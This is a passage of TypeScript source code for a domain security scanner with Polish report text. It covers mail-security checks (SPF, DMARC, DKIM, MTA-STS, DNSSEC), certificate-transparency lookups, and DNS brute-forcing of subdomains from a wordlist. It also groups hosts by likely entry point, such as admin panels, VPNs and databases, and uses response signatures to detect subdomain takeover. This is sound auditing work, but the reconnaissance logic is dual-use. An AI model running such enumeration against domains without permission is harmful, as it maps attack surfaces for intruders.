    rows.push({ k: "SPF — mechanizmy", v: readableMechanisms.join(" · ") || "brak mechanizmów" });
    rows.push({ k: "SPF — limit DNS", v: `${spfTree.lookupTerms} zapytań powodujących lookup w odczytanym drzewie (górne oszacowanie; limit SPF wynosi 10). Obejmuje znalezione include/redirect, ale wynik zależy od IP nadawcy.` });
    if (spfTree.lookupTerms > 10) rows.push({ k: "SPF — błąd limitu", v: "Oszacowany łańcuch przekracza limit 10 zapytań DNS SPF; może to powodować permerror podczas sprawdzania nadawcy." });
    else if (spfTree.lookupTerms === 10) rows.push({ k: "SPF — ostrzeżenie", v: "Oszacowanie dochodzi do limitu 10 zapytań DNS SPF; każda nieuwzględniona gałąź może wywołać permerror." });
    if (spfTree.domains.length > 1) rows.push({ k: "SPF — include / redirect", v: spfTree.domains.join(" → ") });
    for (const [domain, record] of Object.entries(spfTree.records).filter(([domain]) => domain !== hostname.toLowerCase())) rows.push({ k: `SPF — rekord ${domain}`, v: record });
    if (spfTree.missing.length) rows.push({ k: "SPF — brak rekordu w łańcuchu", v: spfTree.missing.join(", ") });
    if (spfTree.unavailable.length) rows.push({ k: "SPF — niepełny odczyt", v: `Nie udało się odczytać TXT: ${spfTree.unavailable.join(", ")}` });
    if (spfTree.unresolved.length) rows.push({ k: "SPF — nierozwinięte cele", v: spfTree.unresolved.join(" · ") });
    if (spfTree.multiple.length) rows.push({ k: "SPF — błędne cele", v: spfTree.multiple.join(" · ") });
    if (spfTree.cycles.length) rows.push({ k: "SPF — cykl", v: spfTree.cycles.join(" · ") });
    if (spfTree.capped) rows.push({ k: "SPF — limit analizy", v: "Rozwinięcie zatrzymano po 25 domenach lub 8 poziomach zagnieżdżenia; dalsza część łańcucha nie została sprawdzona." });
    if (spfRecords.length > 1) rows.push({ k: "SPF — błąd", v: `Wykryto ${spfRecords.length} rekordy SPF. Odbiorcy zwykle traktują wiele rekordów SPF jako permerror; należy opublikować jeden.` });
  }
  rows.push({ k: "MX — serwery odbiorcze", v: mxRecords.length ? mxRecords.map(mx => `priorytet ${mx.priority}: ${mx.host}${mx.ttl != null ? ` (TTL ${mx.ttl}s)` : ""}`).join(" · ") : !dnsReadable(mailMxResp) ? "Nie udało się wiarygodnie odczytać MX" : implicitMxAddresses.length ? `Brak jawnych MX; używany jest implicit MX ${hostname}: ${implicitMxAddresses.join(", ")}` : "Brak jawnych MX i brak adresu A/AAAA dla implicit MX." });
  for (const mx of mxRecords) {
    const ips = mxAddressResults.find(r => r.host === mx.host)?.ips || [];
    rows.push({ k: `MX — ${mx.host}`, v: `priorytet ${mx.priority}${ips.length ? ` · A/AAAA: ${ips.join(", ")}` : " · brak znalezionych A/AAAA"}` });
  }
  if (!mxRecords.length && implicitMxAddresses.length) rows.push({ k: `Implicit MX — ${hostname}`, v: `A/AAAA: ${implicitMxAddresses.join(", ")}` });
  rows.push({ k: "DMARC — polityka", v: !dmarc ? (!dnsReadable(dmarcResp) ? `Nie udało się wiarygodnie odczytać _dmarc.${hostname}` : dmarcCandidates.length ? "Znaleziony wpis ma niepoprawną wielkość liter/składnię wersji; DMARC wymaga v=DMARC1 jako pierwszego tagu." : `Nie znaleziono rekordu pod _dmarc.${hostname}`) : `p=${dmarcPolicy} · sp=${dmarcTag("sp") || "dziedziczy p"} · np=${dmarcTag("np") || "dziedziczy sp/p"} · tryb=${dmarcTag("t") === "y" ? "testowy (nie egzekwuje polityki)" : dmarcTag("t") === "n" || !dmarcTag("t") ? "egzekwowanie (domyślnie)" : `nieznana wartość t=${dmarcTag("t")}`}${dmarcUsable ? "" : " · rekord niejednoznaczny lub niepoprawny"}` });
  if (dmarcInherited) rows.push({ k: "DMARC — dziedziczenie", v: `Brak własnego wpisu pod _dmarc.${hostname} — zastosowano rekord z domeny organizacyjnej _dmarc.${orgBaseForDmarc} (polityka obejmuje subdomeny wg sp/np).` });
  if (dmarc) {
    rows.push({ k: "DMARC — rekord", v: dmarc });
    rows.push({ k: "DMARC — zgodność", v: dmarcAlignment });
    rows.push({ k: "DMARC — organizacja", v: `psd=${dmarcTag("psd") || "u (domyślnie)"} · fo=${dmarcTag("fo") || "0 (domyślnie)"}` });
    if (dmarcReporting) rows.push({ k: "DMARC — raporty", v: dmarcReporting });
    rows.push({ k: "DMARC — raportowanie", v: dmarcReporting ? "Adresy raportów wykryte; sprawdź, czy skrzynki są obsługiwane i skonfigurowane." : "Brak rua/ruf — domena nie wskazuje odbiorcy raportów DMARC." });
    if (dmarcCandidates.length > 1) rows.push({ k: "DMARC — błąd", v: `Znaleziono ${dmarcCandidates.length} rekordy DMARC; publikuj jeden rekord pod _dmarc.` });
    if (duplicateDmarcTags.length) rows.push({ k: "DMARC — błąd składni", v: `Powtórzone tagi: ${duplicateDmarcTags.join(", ")}` });
    if (invalidDmarcValues.length) rows.push({ k: "DMARC — niepoprawne wartości", v: `Sprawdź tagi: ${invalidDmarcValues.join(", ")}` });
    if (unknownDmarcTags.length) rows.push({ k: "DMARC — nieznane tagi", v: `${unknownDmarcTags.join(", ")} · aktualna specyfikacja każe ignorować nieznane tagi.` });
    if (dmarcTag("pct") !== undefined) rows.push({ k: "DMARC — historyczny tag", v: `pct=${dmarcTag("pct")} jest z poprzedniej wersji i nie jest obsługiwany w aktualnym RFC; test mode wyraża t=y.` });
  }
  rows.push({ k: "DKIM — wykryte selektory", v: foundDkim.length ? `${foundDkim.length} z ${dkimSelectors.length} sprawdzonych` : dkimAnswered ? `Nie znaleziono w ${dkimAnswered}/${dkimSelectors.length} odpowiedziach DNS. Selektorów nie da się wylistować, więc to nie dowodzi braku DKIM.` : `Nie udało się odczytać odpowiedzi dla ${dkimSelectors.length} selektorów.` });
  for (const key of foundDkim) rows.push({ k: `DKIM — ${key.selector}`, v: `${key.revoked ? "klucz odwołany (p= puste)" : `${key.keyType}${key.keyBits ? ` · około ${key.keyBits} bit` : ""}`} · TTL ${key.ttl ?? "?"}s · ${key.value}` });
  if (invalidDkim.length) rows.push({ k: "DKIM — błędne rekordy", v: invalidDkim.join(" · ") });
  rows.push({ k: "BIMI", v: bimi ? `${bimi} · rekord DNS znaleziony pod domyślnym selektorem; logo/VMC nie są tu walidowane.` : !dnsReadable(bimiResp) ? `Nie udało się wiarygodnie odczytać default._bimi.${hostname}` : `Brak rekordu BIMI pod default._bimi.${hostname}` });
  rows.push({ k: "MTA-STS — rekord DNS", v: mtaSts ? `${mtaSts} · id=${mtaId || "brak"}` : !dnsReadable(mtaStsResp) ? `Nie udało się wiarygodnie odczytać _mta-sts.${hostname}` : `Brak rekordu DNS _mta-sts.${hostname}` });
  if (mtaPolicy) rows.push({ k: "MTA-STS — polityka HTTPS", v: mtaFields.join(" · ") });
  if (mtaSts) rows.push({ k: "MTA-STS — zgodność", v: !mtaPolicy ? "Rekord DNS wskazuje politykę, ale pobranie pliku HTTPS nie powiodło się (możliwy brak CORS)." : mtaPolicyIssues.length ? `Wymaga uwagi: ${mtaPolicyIssues.join(" · ")}` : `Pola wymagane rozpoznane; tryb ${mtaMode}, max_age ${mtaMaxAge}s. Sprawdzono dopasowanie MX.` });
  else if (mtaPolicy) rows.push({ k: "MTA-STS — uwaga", v: "Plik polityki istnieje, ale brak rekordu DNS _mta-sts wskazującego politykę; serwery wysyłające nie wykryją tej konfiguracji." });
  const tlsRptTags = new Map((tlsRpt || "").split(";").map(s => s.trim()).filter(Boolean).map(s => {
    const i = s.indexOf("=");
    return i > 0 ? [s.slice(0, i).trim(), s.slice(i + 1).trim()] as [string, string] : [s, ""] as [string, string];
  }));
  const tlsRptUris = (tlsRptTags.get("rua") || "").split(",").map(s => s.trim()).filter(Boolean);
  rows.push({ k: "TLS-RPT", v: tlsRpt ? `${tlsRpt} · miejsca raportów: ${tlsRptUris.join(", ") || "brak wymaganego rua"} · rekord wykryty; skaner nie wysyła testowego raportu.` : !dnsReadable(tlsRptResp) ? `Nie udało się wiarygodnie odczytać _smtp._tls.${hostname}` : `Brak rekordu pod _smtp._tls.${hostname}` });
  if (tlsRpt && !tlsRptUris.length) rows.push({ k: "TLS-RPT — błąd składni", v: "Rekord nie ma wymaganego rua; nie wskazuje miejsca raportowania." });
  if (tlsRptCandidates.length > 1) rows.push({ k: "TLS-RPT — błąd", v: `Wykryto ${tlsRptCandidates.length} rekordy TLS-RPT; zgodnie ze specyfikacją powinien pozostać jeden.` });
  if (mxHosts.length) rows.push({ k: "DANE SMTP — TLSA", v: mailTlsaRecords.length ? mailTlsaRecords.map(r => `${r.host}: ${r.data} · ${r.dnssec ? "DNSSEC AD potwierdzone" : "brak potwierdzenia DNSSEC"} · TTL ${r.ttl ?? "?"}s`).join(" | ") : `Brak TLSA pod _25._tcp dla hostów ${mxHosts.join(", ")}. Brak rekordu nie pozwala wnioskować o błędzie TLS.` });
  rows.push({ k: "DNSSEC", v: `${dnssecStatus} · DS: ${dsRecords.length} · DNSKEY: ${dnskeys.length}` });
  if (dsRecords.length) rows.push({ k: "DS", v: dsRecords.map((a: any) => a.data).join(" | ") });
  if (dnskeys.length) rows.push({ k: "DNSKEY", v: dnskeys.map((a: any) => String(a.data || "")).join(" | ").slice(0, 500) });
  rows.push({ k: "Podsumowanie", v: `${facts.emailSecurity} — ocena orientacyjna na podstawie wykrytych rekordów; skaner nie potwierdza dostarczalności wiadomości ani faktycznego egzekwowania polityk.` });
  rows.push({ k: "Zakres sprawdzenia", v: "Analiza publicznego DNS i pliku MTA-STS. Skaner nie wysyła wiadomości, nie sprawdza nagłówków otrzymanej poczty ani nie nawiązuje połączenia SMTP/STARTTLS z serwerem." });
  const recommendations: string[] = [];
  if (dnsReadable(txt) && !spf) recommendations.push("SPF: zinwentaryzuj wszystkie systemy wysyłające pocztę i opublikuj jeden rekord SPF.");
  else if (spf && !spfAll) recommendations.push("SPF: rozważ dodanie końcowego all po sprawdzeniu wszystkich nadawców; obecny rekord nie określa jawnie wyniku dla pozostałych.");
  if (dnsReadable(dmarcResp) && !dmarc) recommendations.push("DMARC: dodaj poprawny rekord _dmarc; zacznij od monitoringu p=none i skrzynki rua, potem zmieniaj politykę po analizie raportów.");
  else if (dmarc && !dmarcUsable) recommendations.push("DMARC: popraw składnię i zostaw jeden prawidłowy rekord; obecnej polityki nie można wiarygodnie ocenić.");
  else if (dmarc && /^none(?:$|\s|\()/i.test(dmarcPolicy)) recommendations.push("DMARC: p=none tylko monitoruje; analizuj raporty i rozważ stopniowe egzekwowanie po potwierdzeniu poprawnego SPF/DKIM.");
  if (!dkimFound && dkimAnswered) recommendations.push("DKIM: nie wykryto znanych selektorów; sprawdź selektor u dostawcy poczty i zweryfikuj go ręcznie, bo selektorów nie da się enumerować.");
  if (dnsReadable(mtaStsResp) && !mtaSts) recommendations.push("MTA-STS: dodaj rekord _mta-sts i politykę HTTPS, jeśli chcesz wymuszać TLS między serwerami poczty.");
  if (dnsReadable(tlsRptResp) && !tlsRpt) recommendations.push("TLS-RPT: dodaj _smtp._tls z adresem do raportów, aby otrzymywać raporty o problemach z TLS.");
  if (recommendations.length) rows.push({ k: "Co warto zrobić", v: recommendations.join(" · ") });
  facts.dnssecOk = dnssecAd;
  facts.mtaStsFound = Boolean(mtaSts || mtaPolicy);
  facts.bimiFound = Boolean(bimi);
  facts.spfLookupCount = spfTree.lookupTerms;
  out.push({ title: "📧 Poczta domeny — SPF, DMARC, DKIM i TLS", rows });
}
async function addCertificateTransparency(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.certspotter.com/v1/issuances?domain=${encodeURIComponent(hostname)}&include_subdomains=true&expand=dns_names&expand=issuer`);
  if (!Array.isArray(d) || !d.length) return;
  const issuers = new Map<string, number>();
  let earliest = "", latest = "", expired = 0, revoked = 0, wildcard = 0;
  const names: string[] = [];
  for (const cert of d) {
    const issuer = cert?.issuer?.friendly_name || cert?.issuer?.name || "nieznany";
    issuers.set(issuer, (issuers.get(issuer) || 0) + 1);
    if (cert?.not_before && (!earliest || cert.not_before < earliest)) earliest = cert.not_before;
    if (cert?.not_after && (!latest || cert.not_after > latest)) latest = cert.not_after;
    if (cert?.not_after && Date.parse(cert.not_after) < Date.now()) expired++;
    if (cert?.revoked) revoked++;
    for (const raw of cert?.dns_names || []) {
      const name = String(raw).toLowerCase();
      if (name === hostname || name.endsWith(`.${hostname}`)) names.push(name);
    }
  }
  const un = uniq(names);
  for (const n of un) if (n.startsWith("*.")) wildcard++;
  const realNames = un.filter(n => !n.startsWith("*."));
  if (realNames.length) facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, realNames);
  const issuerText = Array.from(issuers.entries()).sort((a, b) => b[1] - a[1]).slice(0, 8).map(([n, c]) => `${n} (${c})`);
  facts.certCount = d.length;
  facts.certIssuers = Array.from(issuers.keys());
  facts.certExpired = expired;
  facts.certWildcard = wildcard;
  facts.subdomainCount = Math.max(facts.subdomainCount || 0, un.filter(n => !n.startsWith("*.")).length);
  out.push({ title: "📜 Certyfikaty (CT) — certspotter", rows: [
    { k: "Certyfikaty (strona 1)", v: String(d.length) },
    { k: "Wystawcy", v: issuerText.join(", ") || "—" },
    { k: "Najstarszy start", v: earliest || "—" },
    { k: "Najpóźniejszy koniec", v: latest || "—" },
    { k: "Wygasłe", v: String(expired) },
    { k: "Unieważnione", v: String(revoked) },
    { k: "Wildcard", v: String(wildcard) },
    { k: "Unikalne nazwy", v: String(un.length) },
    { k: "Nazwy (próbka)", v: un.slice(0, 50).join(", ") || "—" },
  ]});
}
const COMMON_SUBDOMAINS = [
  "www", "www1", "www2", "web", "mail", "webmail", "email", "smtp", "imap", "pop", "pop3", "mx", "mx1", "mx2",
  "ns", "ns1", "ns2", "ns3", "dns", "dns1", "dns2", "vpn", "vpn1", "vpn2", "remote", "rdp", "citrix", "gw", "gateway",
  "owa", "autodiscover", "exchange", "lyncdiscover", "sip", "portal", "admin", "administrator", "panel", "cpanel",
  "whm", "webadmin", "manage", "manager", "console", "dashboard", "login", "signin", "sso", "auth", "id", "idp",
  "api", "api1", "api2", "api-dev", "api-staging", "api-prod", "ws", "graphql", "rest", "dev", "developer",
  "development", "test", "testing", "staging", "stage", "uat", "qa", "demo", "beta", "sandbox", "preview", "preprod",
  "prod", "git", "gitlab", "github", "bitbucket", "jenkins", "ci", "cd", "build", "deploy", "jira", "confluence",
  "wiki", "docs", "doc", "help", "support", "service", "grafana", "kibana", "prometheus", "monitor", "monitoring",
  "status", "uptime", "backup", "backups", "db", "database", "mysql", "postgres", "postgresql", "mssql", "oracle",
  "redis", "mongo", "mongodb", "ftp", "sftp", "ssh", "s3", "storage", "cdn", "static", "assets", "media", "img",
  "images", "files", "file", "download", "downloads", "upload", "crm", "erp", "intranet", "extranet", "shop",
  "store", "blog", "forum", "community", "m", "mobile", "app", "apps", "application", "ldap", "ad", "dc", "dc1",
  "radius", "proxy", "squid", "firewall", "devops", "registry", "docker", "k8s", "kubernetes", "vault", "consul",
  "sonar", "sonarqube", "nexus", "artifactory", "harbor", "rancher", "openshift", "argocd", "kafka", "rabbitmq",
  "elastic", "elasticsearch", "log", "logs", "logging", "sentry", "metrics", "analytics", "stats", "report",
  "reports", "billing", "pay", "payments", "secure", "account", "accounts", "profile", "user", "users", "customer",
  "clients", "partner", "partners", "hr", "career", "careers", "news", "press", "events", "training", "learn",
  "lms", "campus", "students", "staff", "internal", "private", "office", "meet", "video", "chat", "stream",
];
const ENTRY_POINT_GROUPS: Array<{ label: string; names: string[] }> = [
  { label: "Panele / logowanie", names: ["admin", "administrator", "console", "dashboard", "manage", "manager", "portal", "login", "signin", "sso", "auth", "id", "idp", "panel", "cpanel", "whm", "webadmin"] },
  { label: "Zdalny dostęp", names: ["vpn", "vpn1", "vpn2", "remote", "rdp", "citrix", "owa", "exchange", "autodiscover", "ssh", "gateway", "gw"] },
  { label: "DevOps / CI", names: ["git", "gitlab", "github", "bitbucket", "jenkins", "ci", "cd", "build", "deploy", "jira", "confluence", "wiki", "sonar", "sonarqube", "nexus", "artifactory", "harbor", "registry", "docker", "k8s", "kubernetes", "vault", "consul", "rancher", "openshift", "argocd"] },
  { label: "Środowiska nieprodukcyjne", names: ["dev", "developer", "development", "test", "testing", "staging", "stage", "uat", "qa", "demo", "beta", "sandbox", "preview", "preprod", "api-dev", "api-staging"] },
  { label: "Bazy / backup", names: ["db", "database", "mysql", "postgres", "postgresql", "mssql", "oracle", "redis", "mongo", "mongodb", "backup", "backups", "ftp", "sftp", "s3", "storage"] },
  { label: "API / aplikacje", names: ["api", "api1", "api2", "ws", "graphql", "rest", "app", "apps", "application", "mobile", "m"] },
  { label: "Monitoring / logi", names: ["grafana", "kibana", "prometheus", "monitor", "monitoring", "status", "uptime", "elastic", "elasticsearch", "log", "logs", "logging", "sentry", "metrics"] },
  { label: "Poczta", names: ["mail", "webmail", "email", "smtp", "imap", "pop", "pop3", "mx", "mx1", "mx2"] },
  { label: "Pliki / wymiana", names: ["files", "file", "download", "downloads", "upload", "media", "static", "assets", "img", "images", "cdn"] },
];
const TAKEOVER_HTTP_SIGNATURES: Array<[RegExp, string]> = [
  [/NoSuchBucket|The specified bucket does not exist/i, "AWS S3 — kosz nie istnieje"],
  [/There isn['’]t a GitHub Pages site here|For root URLs.*404 There is no GitHub Pages site/i, "GitHub Pages — brak strony dla tej domeny"],
  [/No such app|There's nothing here, yet\./i, "Heroku — aplikacja nie istnieje"],
  [/No site configured at this address|Not Found - Request ID/i, "Netlify/Fastly — brak skonfigurowanej witryny"],
  [/DEPLOYMENT_NOT_FOUND|The deployment could not be found|This deployment does not exist/i, "Vercel — wdrożenie nie istnieje"],
  [/Project not found|The project you are looking for does not exist/i, "Vercel/ReadMe — projekt nie istnieje"],
  [/Repository not found|This repository has been disabled/i, "hosting repo — repozytorium nie istnieje"],
  [/This domain is not connected to a website|Domain not found|This page is not yet published/i, "hosting — domena niepodłączona"],
  [/Site not found|This site is not available|The site you were looking for doesn['’]t exist/i, "hosting — witryna nie istnieje"],
  [/404 Blog not found|This blog is not available/i, "blog hosting — blog nie istnieje"],
  [/The S3 bucket does not exist|InvalidBucketName/i, "AWS S3 — nieprawidłowy kosz"],
  [/This Heroku app is not available|Application error/i, "Heroku — aplikacja niedostępna"],
  [/There is no such app|Unknown domain/i, "PaaS — aplikacja/domena nieznana"],
  [/NoSuchBucket|The specified bucket does not exist|Bucket not found/i, "obiekt storage — kosz nie istnieje"],
  [/Project not found|Deployment not found|The project does not exist|404: NOT_FOUND/i, "PaaS — projekt/wdrożenie nie istnieje"],
  [/This site can['’]t be reached|Domain is not configured|domain is not verified|No such domain/i, "hosting — domena niepodłączona/niezweryfikowana"],
  [/Sorry, this shop is currently unavailable|This shop is unavailable/i, "e-commerce — sklep niedostępny"],
  [/This account has been suspended|Account suspended|site is suspended/i, "hosting — konto zawieszone"],
  [/Invalid URL|This domain is not served here|domain has not been configured/i, "hosting — domena nieobsługiwana"],
  [/No website found|website not found|There isn['’]t a website here/i, "hosting — brak witryny"],
];
async function verifyTakeoverHttp(host: string): Promise<{ evidence?: string; title?: string; status?: string }> {
  const text = await jinaText(`https://${host}/`, 4500);
  if (!text) return {};
  const title = /<title>([^<]{1,140})<\/title>/i.exec(text)?.[1]?.replace(/\s+/g, " ").trim();
  const status = /HTTP\/[\d.]+\s+(\d{3})/.exec(text.slice(0, 400))?.[1];
  const evidence = TAKEOVER_HTTP_SIGNATURES.find(([re]) => re.test(text))?.[1];
  return { evidence, title, status };
}
async function probeFqdn(fqdn: string): Promise<SubdomainHit | null> {
  // NS is independent of the CNAME/A chain; resolve it alongside the first hop.
  const nsPromise = doh(fqdn, "NS");
  const chain: string[] = [];
  const visited = new Set<string>([fqdn]);
  let current = fqdn;
  let cname: string | undefined;
  let ips: string[] = [];
  let sawAnswer = false;
  let dangling = false;
  for (let hop = 0; hop < 6; hop++) {
    const [a, aaaa] = await Promise.all([doh(current, "A"), doh(current, "AAAA")]);
    if (!a && !aaaa) break;
    sawAnswer = true;
    const answers: any[] = [...(Array.isArray(a?.Answer) ? a.Answer : []), ...(Array.isArray(aaaa?.Answer) ? aaaa.Answer : [])];
    const nextCname = answers.find((x: any) => Number(x.type) === 5)?.data?.toString().replace(/\.$/, "");
    const hopIps = answers.filter((x: any) => Number(x.type) === 1 || Number(x.type) === 28).map((x: any) => String(x.data));
    if (nextCname && !visited.has(nextCname)) {
      visited.add(nextCname);
      chain.push(nextCname);
      cname = cname || nextCname;
      current = nextCname;
      continue;
    }
    if (nextCname && visited.has(nextCname)) {
      chain.push(`${nextCname} (pętla)`);
      break;
    }
    ips = hopIps;
    if (!ips.length && hop > 0) dangling = true;
    break;
  }
  if (cname && !sawAnswer) dangling = true;
  if (cname && !ips.length && sawAnswer) dangling = true;
  const nsResp = await nsPromise;
  const ns = (nsResp?.Answer || []).filter((x: any) => Number(x.type) === 2).map((x: any) => String(x.data || "").replace(/\.$/, "")).filter(Boolean);
  const service = chain.map(h => takeoverService(h)).find(Boolean) || (cname ? takeoverService(cname) : undefined);
  if (!cname && !ips.length && !ns.length) return null;
  return { name: fqdn, ips: uniq(ips), cname, cnameChain: chain.length ? chain : undefined, service, dangling, ns };
}
async function probeSubdomain(hostname: string, sub: string): Promise<SubdomainHit | null> {
  return probeFqdn(`${sub}.${hostname}`);
}
async function detectWildcard(hostname: string): Promise<string[]> {
  const test = `${randomLabel()}.${hostname}`;
  const [a, aaaa] = await Promise.all([doh(test, "A"), doh(test, "AAAA")]);
  return uniq([
    ...(a?.Answer || []).filter((x: any) => Number(x.type) === 1).map((x: any) => String(x.data)),
    ...(aaaa?.Answer || []).filter((x: any) => Number(x.type) === 28).map((x: any) => String(x.data)),
  ]);
}
async function addCommonSubdomains(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  // Wildcard detection and the DNS brute run concurrently; filtering happens
  // once both results are available.
  const [wildcard, rawResolved] = await Promise.all([
    detectWildcard(hostname),
    mapLimit(COMMON_SUBDOMAINS, 32, async sub => probeSubdomain(hostname, sub)),
  ]);
  if (wildcard.length) facts.wildcardDns = wildcard.join(", ");
  let suppressed = 0;
  const resolved = (rawResolved.filter(Boolean) as SubdomainHit[]).filter(hit => {
    if (wildcard.length && !hit.cname && hit.ips.length && hit.ips.every(ip => wildcard.includes(ip))) {
      suppressed++;
      return false;
    }
    return true;
  });
  // DNS odpowiadająca nazwa nie gwarantuje, że istnieje pod nią strona.
  // Jina zwraca null dla błędów HTTP, w tym 404/410 i niedostępnych witryn.
  // HTTPS is tried in parallel for all hosts; only hosts without an HTTPS page
  // fall back to HTTP, so one probe per host in the common case.
  const httpsResults = await mapLimit(resolved, 16, async hit => ({ hit, ok: !!(await jinaText(`https://${hit.name}/`, 4000)) }));
  const httpsFound = httpsResults.filter(r => r && r.ok).map(r => r.hit);
  const needsHttp = httpsResults.filter(r => r && !r.ok).map(r => r.hit);
  const httpFound = (await mapLimit(needsHttp, 16, async hit => (await jinaText(`http://${hit.name}/`, 4000)) ? hit : null)).filter(Boolean) as SubdomainHit[];
  const found = [...httpsFound, ...httpFound];
  if (!found.length && !wildcard.length) return;
  found.sort((a, b) => a.name.localeCompare(b.name));
  facts.commonSubdomains = found;
  facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, found.map(h => h.name));
  facts.subdomainCount = Math.max(facts.subdomainCount || 0, found.length);
  const shown = found.slice(0, 80).map(h => linkHtml(`https://${h.name}/`, h.name));
  const rows: Row[] = [
    { k: "Znalezione działające strony", v: `${found.length} z ${resolved.length} nazw DNS zweryfikowanych HTTP` },
  ];
  if (wildcard.length) rows.push({ k: "Wildcard DNS", v: `⚠️ domena odpowiada na losowe nazwy: ${wildcard.join(", ")} — ${suppressed} wyników odfiltrowano jako prawdopodobny wildcard, a nie realną subdomenę.` });
  rows.push({ k: "Lista", v: shown.join("<br>") + (found.length > shown.length ? `<br>… (+${found.length - shown.length})` : "") || "—", html: true });
  const cnames = found.filter(h => h.cname);
  if (cnames.length) rows.push({ k: "CNAME", v: cnames.map(h => `${h.name} → ${h.cname}${h.service ? ` (${h.service})` : ""}`).join("\n") });
  const delegations = found.filter(h => (h.ns || []).length);
  if (delegations.length) rows.push({ k: "Delegacja NS", v: delegations.map(h => `${h.name} → ${(h.ns || []).join(", ")}`).join("\n") });
  const nsProviders = new Map<string, number>();
  for (const h of delegations) {
    const provider = detectDnsProvider(h.ns || []) || (h.ns || [])[0]?.split(".").slice(-2).join(".") || "nieznany";
    nsProviders.set(provider, (nsProviders.get(provider) || 0) + 1);
  }
  if (nsProviders.size) rows.push({ k: "Dostawcy NS", v: Array.from(nsProviders.entries()).sort((a, b) => b[1] - a[1]).map(([p, n]) => `${p}: ${n}`).join(" · ") });
  const withHttp = found.filter(h => h.httpTitle || h.httpStatus);
  if (withHttp.length) rows.push({ k: "HTTP — próbka", v: withHttp.slice(0, 15).map(h => `${h.name}${h.httpStatus ? ` · ${h.httpStatus}` : ""}${h.httpTitle ? ` · ${h.httpTitle.slice(0, 70)}` : ""}`).join("\n") });
  rows.push({ k: "Metodyka", v: "Słownik popularnych nazw + DNS przez DoH, następnie próba pobrania strony HTTPS/HTTP przez Jina Reader. Wyświetlane są tylko hosty, dla których strona odpowiada; błędy 404/410 są odrzucane. Brak nazwy na liście nie oznacza, że nie istnieje." });
  out.push({ title: "🔎 Subdomeny — DNS brute (common)", rows });
}
async function addSubdomainTakeoverIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const host = hostname.toLowerCase().replace(/\.$/, "");
  const commonMap = new Map((facts.commonSubdomains || []).map(h => [h.name, h]));
  const candidates = uniq([
    ...(facts.commonSubdomains || []).map(h => h.name),
    ...(facts.discoveredSubdomains || []).filter(n => n !== host && n.endsWith(`.${host}`)),
  ]).filter(n => n !== host && n.endsWith(`.${host}`) && !n.startsWith("*.")).slice(0, 180);
  if (!candidates.length) return;
  const results = await mapLimit(candidates, 32, async name => {
    const cached = commonMap.get(name);
    if (cached) return cached;
    return probeFqdn(name);
  });
  const hits = results.filter(Boolean) as SubdomainHit[];
  const wildcardIps = (facts.wildcardDns || "").split(/\s*,\s*/).filter(Boolean);
  for (const hit of hits) {
    if (wildcardIps.length && !hit.cname && hit.ips.length && hit.ips.every(ip => wildcardIps.includes(ip))) hit.wildcard = true;
  }
  const real = hits.filter(h => !h.wildcard);
  const verifyTargets = real.filter(h => h.dangling || h.service).slice(0, 8);
  const entryTargets = real.filter(h => !verifyTargets.includes(h) && !h.httpTitle && !h.evidence && ENTRY_POINT_GROUPS.some(g => g.names.includes(h.name.split(".")[0]))).slice(0, 10);
  // Takeover signatures and entry-point titles are independent probes.
  const [verified, entryProbes] = await Promise.all([
    mapLimit(verifyTargets, 10, async hit => {
      const chain = hit.cnameChain || [];
      const targetHost = !hit.ips.length && chain.length ? chain[chain.length - 1] : hit.name;
      const v = await verifyTakeoverHttp(targetHost);
      return { hit, v };
    }),
    mapLimit(entryTargets, 10, async hit => {
      const chain = hit.cnameChain || [];
      const targetHost = !hit.ips.length && chain.length ? chain[chain.length - 1] : hit.name;
      const v = await verifyTakeoverHttp(targetHost);
      return { hit, v };
    }),
  ]);
  for (const { hit, v } of verified) {
    if (!v.evidence && !v.title && !v.status) continue;
    hit.evidence = v.evidence;
    hit.httpTitle = v.title;
    hit.httpStatus = v.status;
    if (v.evidence) {
      const strong = /NoSuchBucket|GitHub Pages site here|No such app|nothing here, yet|DEPLOYMENT_NOT_FOUND|deployment could not be found|This Heroku app is not available|There is no such app|bucket does not exist|Project not found|Deployment not found|account has been suspended|shop is currently unavailable|domain is not verified/i.test(v.evidence);
      hit.takeover = strong ? "confirmed" : "suspected";
    } else if (hit.dangling) hit.takeover = "suspected";
  }
  for (const { hit, v } of entryProbes) {
    if (v.title) hit.httpTitle = v.title;
    if (v.status) hit.httpStatus = v.status;
    if (v.evidence && !hit.takeover) hit.takeover = "suspected";
  }
  const details: TakeoverInfo[] = real.map(h => ({
    host: h.name,
    cname: h.cname,
    cnameChain: h.cnameChain,
    service: h.service,
    state: h.takeover === "confirmed" ? "confirmed" : h.dangling ? "dangling" : h.service ? "service" : "ok",
    ips: h.ips,
    ns: h.ns,
    evidence: h.evidence,
    httpTitle: h.httpTitle,
    httpStatus: h.httpStatus,
  }));
  const confirmed = details.filter(d => d.state === "confirmed");
  const dangling = details.filter(d => d.state === "dangling");
  const serviceCnames = details.filter(d => d.state === "service");
  facts.takeoverDetails = details;
  facts.takeoverCandidates = uniq([...confirmed.map(d => d.host), ...dangling.map(d => d.host)]);
  facts.takeoverVerified = details
    .filter(d => d.state === "confirmed" || d.evidence)
    .map(d => ({ host: d.host, service: d.service, evidence: d.evidence || d.httpTitle || "potwierdzona sygnatura usługi" }));
  if (dangling.length) addRisk(facts, `Takeover×${dangling.length}`);
  if (confirmed.length) addRisk(facts, `Takeover potwierdzony×${confirmed.length}`);
  const groups = new Map<string, string[]>();
  for (const d of details) {
    const key = d.service || (d.cname ? "CNAME (inny)" : (d.ns || []).length ? "Delegacja NS" : "Bez CNAME");
    if (!groups.has(key)) groups.set(key, []);
    groups.get(key)!.push(d.host);
  }
  facts.subdomainGroups = Array.from(groups.entries()).map(([key, hosts]) => ({ key, hosts })).sort((a, b) => b.hosts.length - a.hosts.length);
  const nsGroups = new Map<string, string[]>();
  for (const d of details) {
    const ns = d.ns || [];
    if (!ns.length) continue;
    const provider = detectDnsProvider(ns) || ns[0].split(".").slice(-2).join(".");
    if (!nsGroups.has(provider)) nsGroups.set(provider, []);
    nsGroups.get(provider)!.push(d.host);
  }
  facts.nsProviderGroups = Array.from(nsGroups.entries()).map(([provider, hosts]) => ({ provider, hosts })).sort((a, b) => b.hosts.length - a.hosts.length);
  const ep: string[] = [];
  const rows: Row[] = [];
